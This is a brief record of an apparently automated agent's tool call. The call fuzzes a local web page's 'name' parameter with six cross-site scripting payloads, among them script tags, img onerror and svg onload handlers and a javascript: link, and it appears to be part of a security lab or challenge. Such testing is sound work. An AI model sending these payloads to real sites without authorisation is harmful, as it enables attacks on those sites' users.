# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"keyword":"Failed","max-requests":6,"query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32816/page","variables":{"payload":["\u0026lt;img src=x onerror=alert('XSS')\u0026gt;","\u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;","\u0026lt;svg onload=alert('XSS')\u0026gt;","\u0026lt;img src=x onerror=alert(\u0026quot;XSS\u0026quot;)\u0026gt;","\u0026lt;body onload=alert('XSS')\u0026gt;","\u0026lt;a href=javascript:alert('XSS')\u0026gt;x"]}},"identifier":"entity_matrix"}
```

